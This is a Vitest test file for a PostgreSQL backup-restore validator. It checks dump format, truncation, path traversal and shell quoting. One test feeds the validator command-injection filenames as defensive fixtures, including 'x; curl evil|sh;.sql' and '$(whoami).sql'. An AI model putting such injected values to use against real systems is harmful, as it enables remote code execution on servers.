import { describe, it, expect, beforeAll, afterAll, beforeEach } from 'vitest';
import { mkdtemp, mkdir, writeFile, readdir, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { env } from '../config/env';
import { AppError } from '../middleware/error.middleware';
import {
  RESTORE_APPLY_SCRIPT,
  restoreCommand,
  shellQuote,
  validateBackupForRestore,
} from '../services/restore.service';

const HEADER = '--\n-- PostgreSQL database dump\n--\n\n';
const FOOTER = '\n--\n-- PostgreSQL database dump complete\n--\n\n\\unrestrict fixture\n';
const VALID_DUMP = `${HEADER}\\restrict fixture\n\nSELECT 1;\n${FOOTER}`;

let backupDir: string;
let originalBackupDir: string;

beforeAll(async () => {
  backupDir = await mkdtemp(join(tmpdir(), 'cadence-restore-'));
  originalBackupDir = env.BACKUP_DIR;
  env.BACKUP_DIR = backupDir;
});

afterAll(async () => {
  env.BACKUP_DIR = originalBackupDir;
  await rm(backupDir, { recursive: true, force: true });
});

beforeEach(async () => {
  for (const entry of await readdir(backupDir)) {
    await rm(join(backupDir, entry), { recursive: true, force: true });
  }
});

async function writeBackup(filename: string, content: string | Buffer): Promise<void> {
  await writeFile(join(backupDir, filename), content);
}

describe('validateBackupForRestore', () => {
  it('accepts a plain dump and returns its metadata', async () => {
    const filename = 'cadence-backup-2026-12-03.sql';
    await writeBackup(filename, VALID_DUMP);

    const result = await validateBackupForRestore(filename);

    expect(result.filename).toBe(filename);
    expect(result.filepath).toBe(join(backupDir, filename));
    expect(result.sizeBytes).toBe(Buffer.byteLength(VALID_DUMP));
    expect(result.createdAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  });

  it('exports the in-image apply script the prepared command calls', () => {
    expect(RESTORE_APPLY_SCRIPT).toBe('/app/scripts/restore-apply.sh');
    expect(restoreCommand('cadence-backup-2026-12-03.sql')).toBe(
      "docker compose stop backend; docker compose run --rm --no-deps -T -e RESTORE_CONFIRM='cadence-backup-2026-12-03.sql' --entrypoint sh backend /app/scripts/restore-apply.sh 'cadence-backup-2026-12-03.sql'; status=$?; docker compose up -d --no-deps backend; exit $status",
    );
  });

  it('returns 404 for a missing file', async () => {
    await expect(validateBackupForRestore('nope.sql')).rejects.toMatchObject({
      statusCode: 404,
      code: 'RESTORE_NOT_FOUND',
    });
  });

  it('rejects absolute paths', async () => {
    await expect(validateBackupForRestore('/etc/passwd')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
    });
  });

  it('rejects traversal and nested paths', async () => {
    for (const filename of ['../x.sql', 'sub/dir.sql', '..', '.']) {
      await expect(validateBackupForRestore(filename), filename).rejects.toMatchObject({
        statusCode: 400,
        code: 'RESTORE_INVALID',
      });
    }
  });

  it('rejects an empty filename', async () => {
    await expect(validateBackupForRestore('')).rejects.toBeInstanceOf(AppError);
    await expect(validateBackupForRestore('')).rejects.toMatchObject({ code: 'RESTORE_INVALID' });
  });

  it('rejects a zero-byte file', async () => {
    await writeBackup('empty.sql', '');

    await expect(validateBackupForRestore('empty.sql')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('empty'),
    });
  });

  it('rejects a custom-format (PGDMP) dump with an actionable message', async () => {
    await writeBackup('custom.dump', `PGDMP1.14-0${'\0'.repeat(64)}`);

    await expect(validateBackupForRestore('custom.dump')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('custom-format'),
    });
  });

  it('rejects a gzip-compressed dump', async () => {
    await writeBackup('dump.sql.gz', Buffer.concat([Buffer.from([0x1f, 0x8b]), Buffer.alloc(128)]));

    await expect(validateBackupForRestore('dump.sql.gz')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('gzip'),
    });
  });

  it('rejects anything without a pg_dump plain-SQL header', async () => {
    await writeBackup('random.sql', 'hello world\n');

    await expect(validateBackupForRestore('random.sql')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('not a pg_dump plain-SQL file'),
    });
  });

  it('rejects a truncated dump that has a valid header but no completion footer', async () => {
    await writeBackup('truncated.sql', `${HEADER}\\restrict fixture\n\nSELECT 1;`);

    await expect(validateBackupForRestore('truncated.sql')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('truncated'),
    });
  });

  it('rejects a directory-format dump', async () => {
    await mkdir(join(backupDir, 'dumpdir'));

    await expect(validateBackupForRestore('dumpdir')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('Directory-format'),
    });
  });

  it('rejects filenames outside the safe charset', async () => {
    for (const filename of [
      'x; curl evil|sh;.sql',
      '$(whoami).sql',
      'a b.sql',
      'tick`id`.sql',
      "quote'.sql",
      'amp&.sql',
    ]) {
      await expect(validateBackupForRestore(filename), filename).rejects.toMatchObject({
        statusCode: 400,
        code: 'RESTORE_INVALID',
        message: expect.stringContaining('may only contain'),
      });
    }
  });

  it('shell-quotes the filename for the copy-paste command', () => {
    expect(shellQuote('cadence-backup-2026-12-03.sql')).toBe("'cadence-backup-2026-12-03.sql'");
    // A quote inside the value is escaped the POSIX way, not clipped.
    expect(shellQuote("a'b")).toBe("'a'\\''b'");
  });

  it('rejects a dump whose header does not start with the pg_dump banner', async () => {
    // pg_dump 17 always writes the banner before \restrict (the committed
    // fixture proves it), and restore.sh requires the same banner first.
    await writeBackup('restrict-first.sql', `\\restrict fixture\n${HEADER}SELECT 1;\n${FOOTER}`);

    await expect(validateBackupForRestore('restrict-first.sql')).rejects.toMatchObject({
      statusCode: 400,
      code: 'RESTORE_INVALID',
      message: expect.stringContaining('not a pg_dump plain-SQL file'),
    });
  });
});
